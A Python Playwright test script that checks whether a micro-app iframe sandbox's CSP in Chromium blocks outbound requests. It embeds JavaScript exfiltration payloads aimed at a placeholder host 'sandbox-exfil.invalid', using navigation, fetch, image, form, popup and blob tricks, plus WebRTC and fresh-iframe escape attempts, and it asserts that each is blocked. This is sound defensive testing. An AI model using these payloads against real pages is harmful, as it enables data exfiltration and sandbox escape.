"""Real Chromium CSP checks; no application/model/data service is required.

Run with Python Playwright and its Chromium installed. Every external request
must be blocked before it reaches a route, including child self-navigation.
"""
from __future__ import annotations

import html
import json
import socket
import subprocess
from pathlib import Path

from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parents[1]
ATTACKS = {
    "self_navigation": "window['loc'+'ation'].assign('https://sandbox-exfil.invalid/leak?x=1')",
    "link_navigation": "const a=document.createElement('a');a.href='https://sandbox-exfil.invalid/link';document.body.append(a);a.click()",
    "fetch": "fetch('https://sandbox-exfil.invalid/fetch').catch(()=>{})",
    "image": "const i=new Image();i.src='https://sandbox-exfil.invalid/image'",
    "popup": "window.open('https://sandbox-exfil.invalid/popup')",
    "form": "const f=document.createElement('form');f.action='https://sandbox-exfil.invalid/form';document.body.append(f);f.submit()",
    "blob_navigation": "location.href=URL.createObjectURL(new Blob(['<script>location.href=\"https://sandbox-exfil.invalid/blob\"<\\/script>'],{type:'text/html'}))",
}


def document(attack: str, *, permissions: list[str] | None = None, setup: str = "") -> str:
    app = '<main id="ready">Panel loaded</main><script>' + setup + 'setTimeout(()=>{' + attack + '},100)</script>'
    allowed = ["quote"] if permissions is None else permissions
    code = "import {buildMicroSrcDoc} from './src/lib/microSandbox.js'; console.log(buildMicroSrcDoc(" + json.dumps(app) + ",{session:'a'.repeat(48),permissions:" + json.dumps(allowed) + "}));"
    return subprocess.check_output(["node", "--input-type=module", "-e", code], cwd=ROOT, text=True)


def open_secure_host(page) -> None:
    url = "https://micro-host.invalid/"
    page.route(url, lambda route: route.fulfill(content_type="text/html", body="<!doctype html><title>Micro QA</title>"))
    page.goto(url)
    assert page.evaluate("isSecureContext && Boolean(crypto.subtle)")


def check_webrtc(browser) -> dict:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as listener:
        listener.bind(("127.0.0.1", 0))
        listener.setblocking(False)
        port = listener.getsockname()[1]
        connect = (
            "const peer = new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:"
            + str(port) + "'}]}); window.peer = peer; peer.createDataChannel('test'); "
            "peer.createOffer().then(offer => peer.setLocalDescription(offer)).catch(() => {});"
        )

        def packets() -> int:
            count = 0
            while True:
                try:
                    listener.recvfrom(2048)
                except BlockingIOError:
                    return count
                count += 1

        control = browser.new_page()
        open_secure_host(control)
        control.set_content("<script>" + connect + "</script>")
        control.wait_for_timeout(900)
        assert packets() > 0, "Chrome did not send any packets in the local WebRTC control"
        control.close()
        packets()

        page = browser.new_page()
        open_secure_host(page)
        errors = []
        console = []
        page.on("pageerror", lambda error: errors.append(str(error)))
        page.on("console", lambda message: console.append(message.text))
        attack = (
            "try {" + connect + "} catch {} "
            "const content = " + json.dumps(connect) + "; "
            "function createFrame(markup) { const frame = document.createElement('iframe'); "
            "frame.srcdoc = '<scr'+'ipt>'+markup+'</scr'+'ipt>'; document.body.append(frame); } "
            "createFrame(content); "
            "const nav = document.createElement('iframe'); nav.src = 'javascript:' + encodeURIComponent(content); document.body.append(nav); "
            "const blank = document.createElement('iframe'); document.body.append(blank); "
            "try { Reflect.construct(blank.contentWindow.RTCPeerConnection, []); } catch {} "
            "dispatchEvent(new KeyboardEvent('keydown', {key:'Escape'}));"
        )
        # Replay the exact hash-approved script in a new iframe. Even though
        # the browser knows its hash, that realm has no locked bridge.
        replay = (
            "const replay = document.createElement('iframe'); replay.srcdoc = "
            "'<scr'+'ipt>' + approvedSource + '</scr'+'ipt>'; document.body.append(replay); "
        )
        source = document(replay + attack, permissions=[], setup="const approvedSource = document.currentScript.textContent;")
        host = """<script>
        addEventListener('message', event => {
          if (event.source === document.querySelector('iframe').contentWindow && event.data?.type === 'invstbot:escape') {
            window.microNetworkCheckComplete = true;
          }
        });
        </script>"""
        page.set_content(host + '<iframe sandbox="allow-scripts" srcdoc="' + html.escape(source, quote=True) + '"></iframe>')
        page.wait_for_function("window.microNetworkCheckComplete === true", timeout=5000)
        page.wait_for_timeout(900)
        assert packets() == 0, "Untrusted app sent a WebRTC packet"
        assert any("outside its sandbox" in error for error in errors), (errors, console)
        page.close()
    return {"attack": "webrtc_direct_and_fresh_realm", "network_requests": 0, "blocked": True}


def main() -> None:
    results = []
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=True)
        for name, attack in ATTACKS.items():
            page = browser.new_page()
            open_secure_host(page)
            requests = []
            intercepted = []
            failures = []
            logs = []
            page.on("request", lambda req: requests.append(req.url))
            page.on("requestfailed", lambda req: failures.append((req.url, req.failure)))
            page.on("console", lambda msg: logs.append(msg.text))
            # Chromium emits a request event even for an image it rejects with
            # failure='csp'. Such an attempt never reaches the network router.
            def intercept(route):
                intercepted.append(route.request.url)
                route.abort()
            page.route("**/*", intercept)
            page.set_content('<iframe sandbox="allow-scripts" srcdoc="' + html.escape(document(attack), quote=True) + '"></iframe>')
            page.wait_for_timeout(700)
            assert not intercepted, (name, intercepted)
            assert all((url, "csp") in failures for url in requests), (name, requests, failures)
            assert any("blocked" in message.lower() or "violates" in message.lower() for message in logs), (name, logs)
            results.append({"attack": name, "network_requests": len(intercepted), "blocked_attempts": len(requests), "blocked": True})
            page.close()
        results.append(check_webrtc(browser))
        browser.close()
    print(json.dumps({"status": "passed", "checks": results}))


if __name__ == "__main__":
    main()
